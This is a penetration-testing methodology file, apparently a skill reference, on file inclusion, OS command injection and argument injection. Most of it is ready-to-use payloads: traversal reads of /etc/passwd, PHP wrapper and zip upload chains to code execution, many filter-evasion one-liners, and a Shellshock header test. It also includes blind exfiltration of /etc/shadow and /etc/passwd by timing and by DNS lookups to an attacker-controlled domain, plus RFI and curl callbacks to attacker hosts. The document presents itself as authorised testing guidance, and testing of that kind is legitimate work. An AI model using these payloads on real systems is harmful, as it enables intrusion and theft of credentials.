# File & Command Injection — LFI/RFI, OS command

## File Inclusion — LFI/RFI (no official WSTG ID — corpus extension)

Get the app to `include()` an arbitrary local or remote file. LFI is path traversal (general technique in `web-authz`) targeting inclusion functions.

```
https://vulnerable_host/preview.php?file=../../../../etc/passwd
```
When a suffix is appended server-side (`include($_GET['file'].".php")`),
standard substitution fails — bypass techniques:

**Null byte** (`%00`) — truncated the string in older PHP, dropping everything after it including the forced `.php` suffix:
```
?file=../../../../etc/passwd%00
```

**Path/dot truncation** — PHP filenames >4096 bytes silently
truncate with no error; padding the path past that limit can push the
forced extension out of the string entirely (combine with Unicode/double
encoding to help hit the limit).

**PHP wrapper abuse** — read, execute and escalate (the iconv **filter-chain** escalation, which needs no writable file and no `allow_url_include`, plus session/log/proc sources: `php-lfi-chains.md`; `convert.base64-encode` is a *source-read* primitive, not an RCE route):
```
php://filter/convert.base64-encode/resource=FILE     # read source (base64, prevents server-side exec)
data://text/plain;base64,<BASE64_PHP_CODE>            # execute inline code (needs allow_url_include=On)
zip://../avatar/target.jpg%23code                     # execute code.php packed inside an uploaded ZIP
expect://command                                      # direct shell execution (rarely enabled)
```
`zip://` chain (LFI→RCE): create `<?php phpinfo(); ?>` as `code.php`, zip it as `target.zip`, rename to `target.jpg`, upload as an avatar (`zip://` ignores the outer extension), then trigger via `zip://../avatar/target.jpg%23code` (`%23` = `#`).

**RFI**: unsanitized URL passed to an include statement fetches and executes attacker-hosted code directly:
```
https://vulnerable_host/vuln_page.php?file=https://attacker_site/malicious_page
```
Requires `allow_url_include`/`allow_url_fopen` (off by default in modern PHP, still found on legacy stacks); confirm which is set.

## OS Command Injection (WSTG-INPV-12)

Get the underlying shell to execute attacker-supplied commands via unsanitized input reaching a shell-exec API.

```
https://sensitive/cgi-bin/userData.pl?doc=user1.txt|/bin/ls
https://sensitive/something.php?dir=%3Bcat%20/etc/passwd
```

**Chaining operators** (cross-platform where noted): `cmd1|cmd2` (cmd2
regardless), `cmd1||cmd2` (cmd2 only if cmd1 fails), `cmd1&&cmd2` (cmd2
only if cmd1 succeeds), `cmd1&cmd2` (both, regardless). `;` works on
Unix/PowerShell but **not** Windows CMD. Command substitution:
`$(whoami)` or `` `whoami` `` (Unix); output redirection to a
web-reachable path (`whoami > /var/www/html/output.txt`) turns blind
injection into readable injection.

**Old Bash behind CGI** (Bash through 4.3 without the September 2014 patches).
**Signal:** `/cgi-bin/`, `.cgi` or `.sh` on an old Unix host.
**Test:** a function definition in a request header the server hands to the script as an environment variable
(`User-Agent`, `Referer`, `Cookie`, one at a time): `() { :; }; echo; /usr/bin/id`.
- It needs a script in Bash, or one that starts a shell that is Bash: `/bin/sh` is Bash on Red Hat, dash on Debian and
  Ubuntu.
- On a `500`, put `echo Content-Type: text/plain;` before `echo;`.
- Blind: `() { :; }; /bin/sleep 5`, or the DNS form in `skill_ref('web-injection-ssrf', 'detection-vectors')`.

**Proof:** the output of `id` in the answer, or a delay that follows the number of seconds.
**Not it:** the header printed back as text.

**Filter evasion** — methodology first: client- or server-side filter? Blocks special chars, commands, or both? Allow-list or block-list? What OS?
```
URL-encode special chars:  ; → %3b   space → %20   tab → %09   & → %26   \n → %0a
No-space bypass (IFS var):     ${IFS}cat${IFS}/etc/passwd
No-space bypass (brace/tab):   {cat,/etc/passwd}   or a literal tab byte in place of the space
Line-return bypass:            cat</etc/passwd   (redirection input doesn't need a space either)
Backslash-newline bypass:      who\<newline>ami   (shell reassembles across the escaped newline)
Env-var substitution (Linux): ${PATH:0:1} → /   ${IFS} → space   ${LS_COLORS:10:1} → ;
Env-var substitution (Windows): %HOMEPATH:~6,1% → \   (PowerShell: $env:HOMEPATH[0])
Bash brace expansion (bypasses space filtering): ;{cat,/etc/passwd}
Bash tilde expansion (bypasses a literal "/" filter): ;cat${IFS}~/../../etc/passwd
Case modification (Windows, case-sensitive filters): ;WhoAmi
Character shifting (Linux equivalent): ;$(tr "[A-Z]" "[a-z]"<<<"WhoaMi")
Character-filter bypass via hex encoding: ;$(echo${IFS}77686f616d69|xxd${IFS}-r${IFS}-p|bash)
Character insertion (Linux, doesn't break exec): who\ami   w$@hoami   wh'o'ami  (quote count must be even)
Explicit empty-string quote insertion: w""hoami   w''hoami
Backslash-and-slash bypass: /bin/c\at${IFS}/etc/passwd
$@ as a filter-bypass separator (not just execution): who$@ami
Caret insertion (Windows CMD only, not PowerShell): whoa^mi
Wildcard/glob bypass (blocked literal string, unblocked glob): /???/??t${IFS}/???/p??s??
Random-case bypass (case-insensitive targets): CaT${IFS}/etc/passwd
Base64 smuggling (bypasses keyword blocklists): ;bash<<<$(base64 -d<<< d2hvYW1p)
```

**Polyglot command injection** — a payload valid across multiple shell contexts (`sh`/`bash`/`cmd.exe`/PowerShell at once) tests every target shell simultaneously when the backend OS isn't yet confirmed.

**Tricks for surviving what the app appends after the injection point**:
- **Backgrounding long-running commands** (`command &`): keeps the app's process from hanging, which would look like a timeout failure.
- **Trailing arguments the app appends** — if the app builds `your_command <injection> --safe-flag`, terminate your command's argument list before the appended flag (`#` comment on Unix shells, or a null command like `;true;`).

**Data exfiltration** (once blind injection is confirmed but no direct
output channel exists):
```
Time-based, char-by-char:  for c in `seq 0 255`; do RESULT=$(cat /etc/shadow | head -c1); [ "$(printf '%d' "'$RESULT")" = "$c" ] && sleep 5; done
DNS-based:                 nslookup $(cat /etc/passwd | head -1 | base64 | tr -d '=' | cut -c1-32).attacker-controlled-domain.com
```
DNS-based exfiltration is the more practical: it survives inline-response-only egress filtering that still allows outbound DNS.

**Blind confirmation** when no output is returned at all: time-delay commands (`sleep 5` Linux, `timeout /t 5` Windows) and measure response latency; or redirect output to a web-root file and retrieve it via a follow-up request (`;whoami>/var/www/html/poc.txt;` then `curl http://target/poc.txt`); or an out-of-band callback (`curl attacker.com`, `nslookup attacker.com`).

## Argument Injection (shell-free)

A process launched without a shell can still be attacked when attacker data becomes an option, a subcommand, or the input to a second parser. Trace the chain: request value → application validation → argv builder or command-line string → process API → the target's option parser → response/config/auth file parser or subcommand. `execve`/list-form `subprocess` preserves array boundaries (whitespace inside one element is not a new argument); shell strings add tokenization before the program sees `argv`; Windows process creation flattens arguments to one command line and the child runtime parses them back.

**Option and subcommand smuggling.** An attacker value in an operand position that starts with `-` is parsed as an option. List the target binary's security-relevant switches: paths for config, templates, plugins, caches, logs, extraction, uploads and output; options naming a URL scheme or proxy, a certificate, a credential or an auth file; settings that invoke external programs, interpreters, filters, helpers, hooks or dynamic libraries; overrides for configuration and environment, plus search paths and working directory; and subcommands that offer execution, diagnostics, restore, import/export or admin functions. Find out if the binary recognizes `--` as the end-of-options marker, and if the application actually inserts it ahead of the untrusted operand; `--` may be honored by the top-level parser and forgotten after a subcommand switch.

**Argument-boundary breakout.** Look for a second parser: a wrapper that joins argv and re-splits it, custom launchers sensitive to newlines/NUL/quotes, a CGI or interpreter mapping that passes request data as command-line options, or Windows quoting disagreements across parent and child runtimes. Distinguish the shapes explicitly:

```text
["tool", "user --flag"]       one argv element; no split under execve
["tool", "user", "--flag"]    extra argv element reached the target
["tool", "@args.txt"]         one element, then reparsed by the target
```

Logs frequently stringify an argument array and make it look as though splitting occurred; read the child's actual argv from source instrumentation, a wrapper, `/proc/<pid>/cmdline` or the equivalent on that platform before you claim anything.

**Response, config and auth files.** Beyond argv, many programs parse a second grammar: argument files such as `@response-file` (read by compilers and linkers, JVM tooling, or bespoke launchers), options that load a config or credential, an auth/include file or an rc path, or newline-delimited key/value files built from attacker-controlled fields. Trace both control of the file path and control of the content. Note how duplicates resolve, how newlines and comments are treated, escaping rules, include directives. A directive injected through a generated config file can set an identity, host, output path or option that no argv check saw.

**Windows best-fit Unicode-to-ANSI conversion.** Narrow-character calls (`GetCommandLineA`, a narrow `main(int,char**)`, `GetEnvironmentVariableA`, narrow filesystem APIs) translate UTF-16 into the process ANSI code page; under best-fit conversion, characters validated earlier can turn into `-`, `/`, `\`, quotes or letters. Each mapping is a hypothesis tied to one code page (soft hyphen → `-`, fullwidth slash → `/`, compatibility quotes → ASCII). Record the code points, code page, wide input and resulting narrow argv bytes. Wide-character APIs close this boundary but not ordinary option injection.

**Batch files: escaped for the program, parsed by `cmd.exe`.** **Assumption:** an argument array with no shell cannot
inject. On Windows, starting a `.bat` or `.cmd` runs `cmd.exe /c`, whose quoting differs from the C runtime's `\"` that
runtimes escape for, and a command named without an extension can resolve to a batch file. A current runtime version
does not rule it out.
**Signal:** a Windows host and a feature that starts a tool with your value: converters, package-manager wrappers, `.cmd`
launchers. **Where:** `spawn`/`exec.Command`/`Command::new`/`subprocess.run`/`ProcessBuilder` naming a batch file or a bare
command with request data.
**Test:** the value `"&echo MARKER` (blind: `"&nslookup <marker>.<canary>`), with `hello` as control; on a Windows copy you
run, the application's own call from a script file (typed as a one-liner, the shell re-parses the same quote), in
Python `subprocess.run(["test.bat", '"&echo MARKER'])` beside a `test.bat` of `@echo off`. Node answers `EINVAL` since
April 2024 unless `shell` is set.
**Proof:** the marker comes back or resolves. **Not it:** a `.exe` target; a shell the application itself invokes on a
joined string (ordinary command injection, above); an error that only shows the value broke a command line.
**Siblings:** `%VAR%` expansion adding arguments; a planted batch file shadowing a bare name.

**Black-box checks**: compare an ordinary operand with `--option=value`, `-flag`, `@file`, delimiter-bearing, control-character and code-page Unicode variants, confirming the option really exists in the deployed binary and version. **False positives**: one argv element treated only as a positional operand; `--` precedes the value and cannot be bypassed; a strict allowlist preventing option prefixes and preserved through every transform; a delimiter that appears only in a log or display line. Evidence is the child's actual `argv` or the input reaching the second parser; report each primitive separately — controlling options, adding arguments, steering directives, or reaching command execution.

## Next steps

- Command execution confirmed (command injection, or LFI/RFI reaching code execution) on a host in scope → hold a shell with `skill_ref('internal-methodology', 'c2-shells')`, then `skill_ref('linux-host-methodology', 'linux-privesc')` or `skill_ref('windows-host-methodology', 'windows-privesc')` for the OS found. Out-of-scope host → record the finding and stop at the proof.
